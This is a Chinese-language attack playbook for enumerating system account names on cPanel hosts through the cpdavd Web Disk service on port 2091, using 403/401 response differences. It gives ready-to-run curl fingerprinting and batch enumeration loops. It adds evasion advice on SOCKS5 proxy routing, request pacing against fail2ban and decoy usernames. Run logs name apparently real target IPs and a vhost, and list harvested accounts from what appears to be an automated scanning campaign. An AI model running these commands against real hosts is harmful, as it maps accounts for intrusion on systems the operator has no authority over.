# cPanel cpdavd(:2091) Basic 认证用户名存在性 oracle —— 403/401 二分

## 前置条件 / 适用面
- 目标 cPanel 宿主机上 `cpdavd`（Web Disk / DAV 前端）监听 2091/tcp（同形入口还有 2078/tcp），公网可达。
- 无需任何凭据；Basic 口令随便填一个必错值（本文固定 `Zz9!notreal`）。
- 同一 IP 多 vhost 时需带正确的 `Host:` 头，否则可能命中另一个 vhost/404 造成假阴性。
- 通道要按目标择优：能直连就 `curl --noproxy '*'` 回源 IP；源站对扫描来源 DROP 时改走可用 socks5（如 `--socks5-hostname 127.0.0.1:17890`），否则全是 `000`。

## 原理
cpdavd 处理 Basic 认证时先判「用户名是否为本机系统账号」，再校验口令：
- 用户名**存在** → 走另一代码路径：`403 Forbidden` + `Content-Length: 0`，**不带** `WWW-Authenticate`；
- 用户名**不存在** → 常规挑战：`401 Unauthorized` + `Content-Length: 36` + `WWW-Authenticate: Basic realm="Restricted Area"`，body `<html>Authorization Required</html>`。

两种响应与口令真伪无关（口令恒为必错值），且不区分口令错误次数 —— 形成可无限调用的
**403=存在 / 401=不存在** 用户名枚举 oracle，泄漏 `/etc/passwd` 维度的主机系统账号清单。

## 复现命令（替换 IP / VH / 通道）
```bash
P='Zz9!notreal'; VH='<vhost>'; IP='<IP>'
# 直连：PROXY='--noproxy *'；被源站 DROP 时：PROXY='--socks5-hostname 127.0.0.1:17890'
PROXY='--noproxy *'

# 0) 指纹：确认是 cpdavd
curl -sk -m 40 $PROXY -D - -o - "https://$IP:2091/" -H "Host: $VH"
#   → HTTP/1.1 401 Unauthorized
#     Server: cPanel
#     Persistent-Auth: false
#     WWW-Authenticate: Basic realm="Restricted Area"
#     Content-Length: 36
#     <html>Authorization Required</html>
#   旁证：PROPFIND / OPTIONS / PUT / MOVE / MKCOL 未认证一律 401；--digest 只回 Basic 401（未启用 Digest）。

# 1) 双基线
curl -sk $PROXY -u "root:$P"      "https://$IP:2091/" -H "Host: $VH" -o /dev/null -w 'root     %{http_code} %{size_download}\n'
#   → root 403 0            ← 基线 A：用户存在
curl -sk $PROXY -u "zzznouser1:$P" "https://$IP:2091/" -H "Host: $VH" -o /dev/null -w 'zzznouser1 %{http_code} %{size_download}\n'
#   → zzznouser1 401 36     ← 基线 B：用户不存在

# 2) 批量枚举（串行，间隔 1~3s，穿插假名）
for u in root cpanel mysql named dovecot daemon bin mail ftp sshd chrony polkitd adm lp sync operator games rpc rpcuser mailnull dovenull dbus tss apache postfix nobody zzznosuchuser2; do
  curl -sk $PROXY -u "$u:$P" "https://$IP:2091/" -H "Host: $VH" -o /dev/null -w "$u %{http_code} %{size_download}\n"
  sleep 1
done | tee enum.txt

# 3) 判据自检
grep ' 403 0$' enum.txt | cut -d' ' -f1    # 存在（系统账号）
grep ' 401 36$' enum.txt | cut -d' ' -f1   # 不存在
```

## 判据
| 响应 | 含义 |
|---|---|
| `403` + `Content-Length: 0` + **无** `WWW-Authenticate` | 用户名**存在**（本机系统账号） |
| `401` + `Content-Length: 36` + `WWW-Authenticate: Basic` | 用户名**不存在** |
| 其他（403 有 body / 5xx / challenge 页 / 000） | 被前置代理或 WAF 改写，或通道不通，结论作废 |

**必须交错复现 ≥3 轮**（存在→不存在→存在→不存在…）才能排除限流、缓存或连接复用造成的假象。

## 两个致命陷阱（踩了就报假洞）
1. **403 与口令真伪无关**：存在用户无论口令对错都回 `403/0B`（实测含空口令、24 发全 403）；GET/OPTIONS/PROPFIND/HEAD 四方法在 root 下也全 403/0B。⇒ 该端点只能做「用户名存在性」，**绝不能**当口令校验器或口令强度验证面，没有任何成功信号。
2. **@localhost 是假阳性分支**：`root@localhost` 与 `zzz@localhost` 都回 `403/0B`，即带 `@localhost` 后缀时恒 403、不携带存在性语义。判存在性只用裸用户名（`x@<真实域>` 实测 401）。

## 影响边界（别越界宣称）
- 只枚举**主机系统账号**。历史实例 84.200.81.235 实测命中 root / cpanel / mysql / named / dovecot / daemon / bin / mail / ftp / sshd / chrony / polkitd / adm / lp / sync / operator / games / rpc / rpcuser / mailnull / dovenull / dbus / tss / systemd-coreexport（24 个）。
- 带域形式 `root@localhost` 恒 403、`zzz@localhost` 恒 401 ⇒ 判据走系统 passwd 用户，**不是**虚拟邮箱/承租账号维度；`x@<品牌域>` 恒 401。
- 从同源品牌域派生的 cPanel 承租账号候选（示例 ilbet / ilbetcom / il-bet / chgateway / hazaran / talabet 等 12 个）**全部 401** ⇒ 该 oracle 不泄漏站点 cPanel 账号名，**不能**直接转成配置读取入口。
- CVE-2026-29205（cpdavd attachment download 任意文件读取）需**已认证** Web Disk 账号才能触达；只有用户名 oracle、无口令时前置不满足，**不可利用**。只按「无凭据用户名枚举」定 low。

## 失败时的常见原因
- **全部 000 / 超时**：通道不对。源站常对扫描来源 DROP（本机直连 2091/2078 filtered、2082/2083 OPEN 的形态已实测），换 socks5 出口或换来源 IP；不要据此判端口关闭。
- **全部 401**：用户名维度是虚拟账号后端；先验证基线 A（root）是否成立，不成立则此 oracle 对本机无效。
- **全部同一响应**：前置 WAF/网关统一改写，或 Host 头指错 vhost；先看 `Server: cPanel` 指纹是否在。
- **5xx / challenge 页**：请求走了会改写响应的代理或 CDN；改回源直连/socks5。
- **403 但带 body**：不是本 oracle 的存在分支（可能是目录权限/其他中间件），不作数。
- 高频请求可能触发 cpdavd 自身或 fail2ban 限制；保持 ≥1~3s 间隔，出现漂移先冷却再加对照。

## 实测环境记录
### 实例 A（task#192，2026-11-10 20:00–20:12 UTC）
- 全端口 `nmap -Pn -sS -p- 84.200.81.235` 新发现 2091/tcp open。
- 指纹：401 / Server: cPanel / Persistent-Auth: false / WWW-Authenticate: Basic realm="Restricted Area" / 36B。
- 交错 3 轮（root→403 | zznosuchuser1→401 | root→403 | zznosuchuser2→401 | cpanel→403 | zznosuchuser3→401 | root→403 | cpanel→403）稳定不漂移；另命中 redis→403/0B。
- 阴性对照：FTP(21) ProFTPD 对存在/不存在用户同为 331（无 oracle）；IMAP(143) Dovecot 约 2 发错口令即 `IP TEMP BANNED`；MySQL(3306) 有来源白名单。
- 证据落盘：`/root/artex/data/tasks/192/i67594/out/oracle{2,3,4,5,6,7}.txt`、`user_oracle_1.txt`。

### 实例 B（task#238，2026-11-12 21:50–22:05 UTC）
- 目标 216.106.186.112:2091，`Host: my.liyoc.com`；本机 IPv4 直连 2077/2078/2079/2091 全 filtered（源站 DROP），80/443 也不可达，2082/2083 OPEN ⇒ 必须经 mihomo socks5 `127.0.0.1:17890`（出口 68.98.162.175）；平台代理池 21119 本轮整体故障（请求发完 0 字节、20s 超时）不可用。
- 指纹：401 / Server: cPanel / Persistent-Auth: false / WWW-Authenticate: Basic realm="Restricted Area" / 36B。
- 双基线：`root:Zz9!notreal` → 403 / 0B / 无 WWW-Authenticate；`zzznosuchuser1:Zz9!notreal` → 401 / 36B / 带 WWW-Authenticate；无凭据 → 401/36B。3/3 稳定归属。
- 同形入口 2078/tcp 存在（未展开枚举）；`webdisk.liyoc.com`、`webdav.liyoc.com` 经 DoH 均 NXDOMAIN，不存在 443 webdisk 稳定通道。
- 未完成：原计划 root/cpanel/mysql/named/dovecot/redis 与随机名交错 3 轮共 12 次，预算耗尽中断，故**未**取得完整账号清单，只确认 root 存在。续跑脚本 `p.sh` / `oracle.sh`（用法 `./oracle.sh 2091 <ip>`）。
- 证据落盘：`/root/artex/data/tasks/238/i122543/`（`last_hdr.txt`、`last_body.bin`）。

## 证伪条件
若 root 返回 401/36B（而非 403/0B）、或随机名返回 403、或两种响应随请求顺序漂移、或存在分支也带 `WWW-Authenticate` → 本结论不成立。